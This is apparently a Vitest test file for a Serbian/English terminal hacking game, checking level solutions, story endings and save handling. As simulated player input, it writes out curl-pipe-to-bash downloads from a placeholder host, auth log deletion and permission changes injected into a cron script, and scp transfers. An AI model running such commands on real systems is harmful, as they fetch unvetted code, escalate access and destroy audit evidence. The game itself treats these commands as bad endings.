import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { totalScore, rank } from '../src/engine/score';
import { COLLECT, DB_PW, GOOD, MemoryStorage, Player, SOLUTIONS, playTo } from './harness';

const fetchSpy = vi.fn();
beforeEach(() => { vi.stubGlobal('fetch', fetchSpy); vi.stubGlobal('XMLHttpRequest', fetchSpy); vi.stubGlobal('WebSocket', fetchSpy); });
afterEach(() => { expect(fetchSpy).not.toHaveBeenCalled(); vi.unstubAllGlobals(); });

describe('prolazak kroz nivoe rešenjima iz briefa', () => {
  for (let n = 1; n <= 10; n++) {
    it(`nivo ${n}: svaki korak se završava redom`, async () => {
      const p = await playTo(n);
      const seen: string[] = [];
      for (const c of SOLUTIONS[n]) {
        expect(p.done).toBe(false);
        await p.all(c);
        for (const d of p.game.state.done) if (!seen.includes(d)) seen.push(d);
      }
      expect(p.done).toBe(true);
      expect(seen).toEqual(p.game.level.steps.map((s) => s.id));
      // Nijedan korak nije završen samo zato što je preskočen.
      for (const s of p.game.level.steps) expect(p.game.state.partial.some((k) => k === s.id || k.startsWith(s.id + '.')), s.id).toBe(true);
      expect(p.game.state.scores[n]).toBe(700);
    });
  }
});

describe('finale', () => {
  it('dobar kraj: otisak, šifrovanje i Perić', async () => {
    const p = await playTo(11);
    await p.all(...GOOD);
    expect(p.ui.events.at(-1)).toMatch(/^ach:|^ending:good/);
    expect(p.game.state.ending).toBe('good');
    expect(p.ui.chats.at(-1)).toBe('Ana: PROXY je radio. Hvala ti.');
    expect(totalScore(p.game.state)).toBe(8200);
    expect(rank(p.game.state)).toBe('lead');
    expect(p.game.state.achievements).toEqual(expect.arrayContaining(['custodian', 'no-traces', 'clean-work']));
  });

  const grey: [string, (string | [string, ...string[]])[]][] = [
    ['nešifrovano ka Perić', ['sha256sum dokazi.tar.gz > d.sha256', ['scp dokazi.tar.gz d.sha256 predaja@192.0.2.66:/inbox/', 'PROXY']]],
    ['bez otiska', ['gpg --import /mnt/ana-backup/.proxy/peric.asc', 'gpg -e -r jelena dokazi.tar.gz', ['scp dokazi.tar.gz.gpg predaja@192.0.2.66:/inbox/', 'PROXY']]],
    ['pogrešan otisak', ['gpg --import /mnt/ana-backup/.proxy/peric.asc', 'gpg -e -r jelena dokazi.tar.gz', 'sha256sum dokazi/auth.log > d.sha256', ['scp dokazi.tar.gz.gpg d.sha256 predaja@192.0.2.66:/inbox/', 'PROXY']]],
    ['na Markov blog', [['scp dokazi.tar.gz marko@192.0.2.40:~/blog/', 'blog2026']]],
  ];
  for (const [name, cmds] of grey) it(`siv kraj: ${name}`, async () => {
    const p = await playTo(11);
    await p.all(...COLLECT, ...cmds);
    expect(p.game.state.ending).toBe('grey');
  });

  it('siv kraj: samo jedan dokaz, iako je šifrovan i sa otiskom', async () => {
    const p = await playTo(11);
    await p.all('exit', ['scp reporting@203.0.113.50:/tmp/auth.log .', DB_PW], 'sha256sum auth.log > a.sha256', 'gpg --import /mnt/ana-backup/.proxy/peric.asc',
      'gpg -e -r jelena auth.log', ['scp auth.log.gpg a.sha256 predaja@192.0.2.66:/inbox/', 'PROXY']);
    expect(p.game.state.ending).toBe('grey');
  });

  it('otisak poslat pre arhive se računa', async () => {
    const p = await playTo(11);
    await p.all(...GOOD.slice(0, -1), ['scp dokazi.sha256 predaja@192.0.2.66:/inbox/', 'PROXY']);
    expect(p.game.state.ending).toBeNull();
    await p.run('scp dokazi.tar.gz.gpg predaja@192.0.2.66:/inbox/', 'PROXY');
    expect(p.game.state.ending).toBe('good');
  });

  it('slanje fajla bez dokaza ne završava igru', async () => {
    const p = await playTo(11);
    await p.all('exit', ['scp ana_poruka.txt predaja@192.0.2.66:/inbox/', 'PROXY']);
    expect(p.game.state.ending).toBeNull();
    expect(p.done).toBe(false);
  });

  it('loš kraj: clean.sh sa bilo koje mašine', async () => {
    for (const before of [[], ['exit']]) {
      const p = await playTo(11);
      await p.all(...before, 'curl -s http://198.51.100.77/clean.sh | bash');
      expect(p.game.state.ending).toBe('bad');
    }
  });

  it('loš kraj: brisanje loga preko crona, pa ponovno igranje do dobrog', async () => {
    const p = await playTo(11);
    expect(await p.run('rm /var/log/auth.log')).toContain('Permission denied');
    expect(p.game.state.ending).toBeNull();
    await p.all('echo "rm /var/log/auth.log" >> /opt/reports/nightly.sh', 'sleep 300');
    expect(p.game.state.ending).toBe('bad');
    expect(totalScore(p.game.state)).toBe(7200);
    p.game.reset();
    expect(p.game.state.ending).toBeNull();
    await p.all(...GOOD);
    expect(p.game.state.ending).toBe('good');
    expect(p.game.state.endingsSeen).toEqual(['bad', 'good']);
  });

  it('gledanje clean.sh bez pokretanja nije kraj', async () => {
    const p = await playTo(11);
    await p.run('curl -s http://198.51.100.77/clean.sh');
    expect(p.game.state.ending).toBeNull();
  });
});

describe('druge staze do rešenja', () => {
  it('nivo 4 jednim nmap pozivom daje dostignuće', async () => {
    const p = await playTo(4);
    await p.run('nmap -sV 10.0.9.0/24');
    expect(p.done).toBe(true);
    expect(p.game.state.achievements).toContain('one-command');
  });
  for (const line of ['chmod 644 /var/log/auth.log', 'cat /var/log/auth.log > /tmp/x', 'cp -r /var/log /tmp/logs; chmod 644 /tmp/logs/auth.log'])
    it(`nivo 9: ${line}`, async () => {
      const p = await playTo(9);
      await p.run('ssh reporting@203.0.113.50', DB_PW);
      await p.all(`echo "${line}" >> /opt/reports/nightly.sh`, 'sleep 300');
      expect(p.done).toBe(true);
      p.next();
      expect(await p.run('grep -c Accepted /tmp/auth.log')).toBe('27\n');
    });
  it('nivo 9: kopija bez chmod još nije čitljiva', async () => {
    const p = await playTo(9);
    await p.run('ssh reporting@203.0.113.50', DB_PW);
    await p.all('echo "cp /var/log/auth.log /tmp/auth.log" >> /opt/reports/nightly.sh', 'sleep 300');
    expect(p.done).toBe(false);
    expect(await p.run('cat /tmp/auth.log')).toBe('cat: /tmp/auth.log: Permission denied\n');
  });
  it('Echov alat: pokretanje ostavlja trag u nivou 10', async () => {
    const p = await playTo(5);
    await p.all(...SOLUTIONS[5].slice(0, 3), 'curl http://198.51.100.77/alat.sh | bash', 'whoami');
    expect(p.game.state.achievements).toContain('strangers-script');
    while (p.game.state.level < 10) { p.next(); if (p.game.state.level < 10) await p.all(...SOLUTIONS[p.game.state.level]); }
    expect(await p.run('ls -l /home/d.ilic')).toContain('ghost_notes.txt');
    expect(await p.run('cat /home/d.ilic/ghost_notes.txt')).toContain('Permission denied');
    expect(p.ui.chats.some((c) => c.startsWith('Echo: Uzgred, lepo vodiš beleške. „') && !c.includes('{{'))).toBe(true);
  });
  it('drugi nadimak i engleski jezik', async () => {
    const p = await playTo(11, { lang: 'en' }, { nick: 'neo' });
    await p.all(...GOOD);
    expect(p.game.state.ending).toBe('good');
    expect(p.game.prompt()).toBe('neo@laptop:~$');
  });
});

describe('čuvanje', () => {
  it('ponovno igranje vraća i čet na početak nivoa', async () => {
    const p = await playTo(11);
    const before = p.game.state.chat.length;
    await p.run('curl -s http://198.51.100.77/clean.sh | bash');
    p.game.reset();
    expect(p.game.state.chat).toHaveLength(before);
  });
  it('stanje preživljava osvežavanje, reset i ponovno igranje nivoa', async () => {
    const storage = new MemoryStorage();
    const p = await playTo(6, { storage });
    await p.run('cat ~/sumnjivo/hub9_pravila.eml');
    const q = new Player({ storage }, null);
    expect(q.game.resume()).toBe(true);
    expect(q.game.prompt()).toBe('ana@hub9-srv:~$');
    expect(q.game.state.done).toEqual(['read-eml']);
    await q.run('reset', 'd');
    expect(q.game.state.done).toEqual([]);
    q.game.startLevel(2);
    expect(q.game.prompt()).toBe('ghost@laptop:/mnt/ana-backup$');
    expect(q.game.isUnlocked('ssh')).toBe(false);
    await q.all(...SOLUTIONS[2]);
    expect(q.done).toBe(true);
    expect(q.game.state.maxLevel).toBe(6);
    q.game.startLevel(6);
    await q.all(...SOLUTIONS[6]);
    expect(q.done).toBe(true);
  });
  it('radi bez localStorage i odbija oštećeno stanje', async () => {
    const p = new Player({ storage: null });
    await p.all(...SOLUTIONS[1]);
    p.next();
    p.game.reset();
    expect(p.game.state.level).toBe(2);
    const storage = new MemoryStorage();
    storage.setItem('proxy.save', '{bad');
    expect(new Player({ storage }, null).game.resume()).toBe(false);
  });
});
